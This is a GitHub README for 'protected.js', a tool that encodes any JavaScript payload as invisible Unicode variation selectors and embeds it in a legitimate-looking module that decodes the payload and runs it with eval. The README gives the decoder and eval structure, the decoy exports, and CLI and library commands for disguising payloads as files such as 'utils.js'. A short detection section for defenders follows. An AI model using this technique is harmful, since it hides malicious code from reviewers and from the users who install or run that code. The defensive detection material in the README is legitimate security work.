<p align="center">
  <img src="https://img.shields.io/badge/PoC-Steganography-8B5CF6?style=for-the-badge&logo=javascript&logoColor=white" alt="Steganography"/>
  <img src="https://img.shields.io/badge/Unicode-Variation%20Selectors-E34F26?style=for-the-badge&logo=unicode&logoColor=white" alt="Unicode"/>
  <img src="https://img.shields.io/badge/Node.js-12+-339933?style=for-the-badge&logo=nodedotjs&logoColor=white" alt="Node.js"/>
  <img src="https://img.shields.io/badge/Zero-Dependencies-000000?style=for-the-badge&logo=npm&logoColor=white" alt="Zero Deps"/>
</p>

<h1 align="center">protected.js</h1>
<h3 align="center">Invisible Unicode Payload Injector for JavaScript</h3>

<p align="center">
  <i>Hide any JavaScript payload inside a legitimate-looking .js file using invisible Unicode characters</i>
</p>

<p align="center">
  <a href="https://github.com/KONDORDEVSECURITYCORP"><img src="https://img.shields.io/badge/Author-KONDOR%20DEV%20SECURITY-blueviolet?style=flat-square&logo=github" alt="Author"/></a>
  <a href="https://github.com/KONDORDEVSECURITYCORP/protected.js/stargazers"><img src="https://img.shields.io/github/stars/KONDORDEVSECURITYCORP/protected.js?style=flat-square&color=yellow&logo=github" alt="Stars"/></a>
  <a href="https://github.com/KONDORDEVSECURITYCORP/protected.js/network/members"><img src="https://img.shields.io/github/forks/KONDORDEVSECURITYCORP/protected.js?style=flat-square&color=blue&logo=github" alt="Forks"/></a>
  <a href="https://github.com/KONDORDEVSECURITYCORP/protected.js/issues"><img src="https://img.shields.io/github/issues/KONDORDEVSECURITYCORP/protected.js?style=flat-square&color=orange&logo=github" alt="Issues"/></a>
  <a href="LICENSE"><img src="https://img.shields.io/github/license/KONDORDEVSECURITYCORP/protected.js?style=flat-square&color=green" alt="License"/></a>
</p>

<p align="center">
  <a href="#-overview">Overview</a> &bull;
  <a href="#-how-it-works">How It Works</a> &bull;
  <a href="#-quick-start">Quick Start</a> &bull;
  <a href="#-usage">Usage</a> &bull;
  <a href="#-api-reference">API</a> &bull;
  <a href="#-detection-guide">Detection</a>
</p>

---

## Overview

**protected.js** is a proof-of-concept tool that demonstrates a **JavaScript steganography technique** using Unicode Variation Selectors (U+FE00–U+FE0F and U+E0100–U+E01EF).

It encodes any `.js` file into a sequence of **completely invisible Unicode characters** and embeds them inside a normal-looking JavaScript file. When executed, the hidden payload is decoded and runs transparently.

> [!CAUTION]
> This is a **security research tool**. The output files are fully functional and will execute hidden code. Use responsibly and only in authorized environments.

### Key Features

| Feature | Description |
|---------|-------------|
| **Invisible encoding** | Payload becomes 0 visible characters — undetectable in editors & terminals |
| **Legitimate wrapper** | Output file looks like a normal utility module with JSDoc & exports |
| **Round-trip verified** | Built-in integrity check ensures perfect encode/decode fidelity |
| **Zero dependencies** | Only native Node.js modules (`fs`, `path`) — no npm install needed |
| **Full UTF-8 support** | Handles non-ASCII payloads (accents, CJK, emojis) correctly |
| **CLI + Library** | Use standalone or `require()` as a module in your own tools |

---

## How It Works

### Unicode Steganography

Every byte of the payload (0–255) maps to an **invisible Unicode codepoint**:

```
 Byte Range          Unicode Range              Name
 ──────────          ─────────────              ────
 0x00 – 0x0F        U+FE00  – U+FE0F          Variation Selectors VS1–VS16
 0x10 – 0xFF        U+E0100 – U+E01EF         Variation Selectors Supplement VS17–VS256
```

These codepoints render as **zero-width invisible characters** in every editor, terminal, and browser.

### Encoding Flow

```
  payload.js  (source code)
       │
       ▼
  Buffer.from(code, 'utf-8')
       │
       ▼
  Byte array  [99, 111, 110, 115, ...]
       │
       ▼  byteToInvisible() per byte
  Invisible string  "󠄳󠄯󠄮..." (visually empty)
       │
       ▼  Embedded in template literal
  output_infected.js
       │
       ▼  On execution: _proc() → Buffer → eval()
  Original payload runs
```

### Output File Structure

The generated file is designed to **look completely legitimate**:

```javascript
/**
 * helpers.js — Utility module
 * @module helpers
 * @version 1.0.0
 */
const os = require('os');
const path = require('path');

// Decoder (compact, looks like a normal transform)
const _proc = v => [...v].map(w => ( /* ... */ ));

// ↓ The backticks below APPEAR empty but contain the full payload
eval(Buffer.from(_proc(` `)).toString('utf-8'));
//                       ↑ invisible codepoints here

// Public API (cover)
module.exports = { normalizePath, getRuntime, prettyJSON };
```

---

## Quick Start

```bash
# Clone
git clone https://github.com/KONDORDEVSECURITYCORP/protected.js.git
cd protected.js

# Run demo (creates hello_world.js → hello_world_infected.js)
node protected.js

# Execute the infected file — runs the hidden payload
node hello_world_infected.js
```

---

## Usage

### CLI Reference

```bash
node protected.js [options]
```

| Flag | Alias | Description | Default |
|------|-------|-------------|---------|
| `--input <file>` | `-i` | JavaScript file to hide as payload | *auto-creates hello_world.js* |
| `--out <file>` | `-o` | Output file name | `<input>_infected.js` |
| `--show` | `-s` | Analysis only — no file generated | `false` |
| `--help` | `-h` | Show help | — |

### Examples

```bash
# Default demo — encode built-in hello world
node protected.js

# Hide a custom payload
node protected.js --input payload.js

# Custom output name (disguise as a utility)
node protected.js --input payload.js --out utils.js

# Analysis only — inspect the encoding without generating a file
node protected.js --input payload.js --show
```

### Sample Output

```
  [+] Payload leído: payload.js
  [+] Tamaño: 243 bytes
  [+] Codificación verificada (round-trip OK)
  [+] 243 bytes → 243 chars invisibles

  ────────────────────────────────────────────────────────────────────
  ANÁLISIS BYTE-A-BYTE DEL ENCODING protected
  ────────────────────────────────────────────────────────────────────
  Char  │ Dec │ Hex  │ Codepoint Unicode Invisible      │ Rango
  c     │  99 │ 0x63 │ U+E0153                          │ VS100 (U+E0100 rango alto)
  o     │ 111 │ 0x6F │ U+E015F                          │ VS112 (U+E0100 rango alto)
  ...

  ═════════════════════════════════════════════════════════════════════
  RESUMEN DEL PROCESO protected
  ═════════════════════════════════════════════════════════════════════
  Archivo de entrada:     payload.js
  Archivo de salida:      payload_infected.js
  Bytes del payload:      243 bytes
  Chars invisibles:       243 codepoints Unicode
  Compresión visual:      243 bytes → 0 chars visibles
```

---

## API Reference

Use `protected.js` as a library in your own Node.js tools:

```javascript
const {
  encodeToInvisible,
  decodeFromInvisible,
  buildOutputFile,
  byteToInvisible
} = require('./protected');
```

### `encodeToInvisible(code)`

Encodes a JavaScript string into invisible Unicode characters.

```javascript
const invisible = encodeToInvisible("console.log('hello')");
// invisible.length === byte count of input
// visually appears as ""
```

| Param | Type | Description |
|-------|------|-------------|
| `code` | `string` | JavaScript source to encode |
| **Returns** | `string` | Invisible Variation Selector sequence |

---

### `decodeFromInvisible(invisible)`

Decodes invisible characters back to the original JavaScript.

```javascript
const original = decodeFromInvisible(invisible);
// original === "console.log('hello')"
```

| Param | Type | Description |
|-------|------|-------------|
| `invisible` | `string` | Encoded invisible string |
| **Returns** | `string` | Recovered JavaScript source |

---

### `byteToInvisible(byte)`

Converts a single byte (0–255) to its invisible Unicode character.

```javascript
byteToInvisible(65);  // 'A' → U+E0141 (invisible)
byteToInvisible(10);  // '\n' → U+FE0A (invisible)
```

---

### `buildOutputFile(invisiblePayload, originalName, originalBytes)`

Generates the complete output file content with the embedded invisible payload.

```javascript
const fs = require('fs');
const output = buildOutputFile(invisible, 'payload.js', 512);
fs.writeFileSync('output.js', output, 'utf-8');
```

---

### Full Library Example

```javascript
const fs = require('fs');
const { encodeToInvisible, decodeFromInvisible, buildOutputFile } = require('./protected');

// 1. Read payload
const payload = fs.readFileSync('my_payload.js', 'utf-8');

// 2. Encode to invisible
const invisible = encodeToInvisible(payload);
console.log(`${Buffer.byteLength(payload)} bytes → ${invisible.length} invisible chars`);

// 3. Verify integrity
console.log('Round-trip OK:', decodeFromInvisible(invisible) === payload);

// 4. Generate output file
const output = buildOutputFile(invisible, 'my_payload.js', Buffer.byteLength(payload));
fs.writeFileSync('legit_module.js', output, 'utf-8');

// 5. Run it
// $ node legit_module.js  → executes hidden payload
```

---

## Detection Guide

For blue teams and defenders — indicators to detect this technique:

| Indicator | How to Check |
|-----------|-------------|
| **Variation Selectors in .js files** | Scan for codepoints in U+FE00–U+FE0F and U+E0100–U+E01EF ranges |
| **eval() with template literals** | Grep for `eval(Buffer.from(` patterns |
| **File size vs visible content** | Large file size but minimal visible code is suspicious |
| **_proc() decoder pattern** | The compact decoder function using `codePointAt` + range checks |

### Detection One-Liner

```bash
# Find .js files containing Variation Selector codepoints
node -e "
  const fs = require('fs');
  const f = fs.readFileSync(process.argv[1], 'utf-8');
  const vs = [...f].filter(c => {
    const cp = c.codePointAt(0);
    return (cp >= 0xFE00 && cp <= 0xFE0F) || (cp >= 0xE0100 && cp <= 0xE01EF);
  });
  console.log(vs.length ? '⚠ DETECTED: ' + vs.length + ' invisible chars' : '✓ Clean');
" target_file.js
```

---

## Technical Notes

| Aspect | Detail |
|--------|--------|
| **Encoding ratio** | 1 byte → 1 invisible codepoint (no compression) |
| **UTF-8 handling** | Full support — accents, CJK, emojis encoded correctly |
| **Surrogate pairs** | High codepoints (>U+FFFF) handled via `[...string]` spread |
| **Limitations** | `eval()` blocked by strict CSP policies; some linters flag it |
| **Cover exports** | `normalizePath`, `getRuntime`, `prettyJSON` — functional decoy API |

---

## Disclaimer

> [!WARNING]
> This tool is provided **exclusively for educational purposes and authorized security research**. Using it to inject malicious payloads into software without explicit authorization is **illegal**. The author assumes no liability for misuse.

---

<p align="center">
  <a href="https://github.com/KONDORDEVSECURITYCORP">
    <img src="https://img.shields.io/badge/GitHub-KONDORDEVSECURITYCORP-181717?style=for-the-badge&logo=github" alt="GitHub"/>
  </a>
  <a href="https://t.me/KONDORDEVSECURITY">
    <img src="https://img.shields.io/badge/Telegram-KONDORDEVSECURITY-26A5E4?style=for-the-badge&logo=telegram&logoColor=white" alt="Telegram"/>
  </a>
</p>

<p align="center">
  <sub>Developed with expertise by <b>KONDOR DEV SECURITY CORP</b></sub><br>
  <sub>MIT License &copy; 2026</sub>
</p>
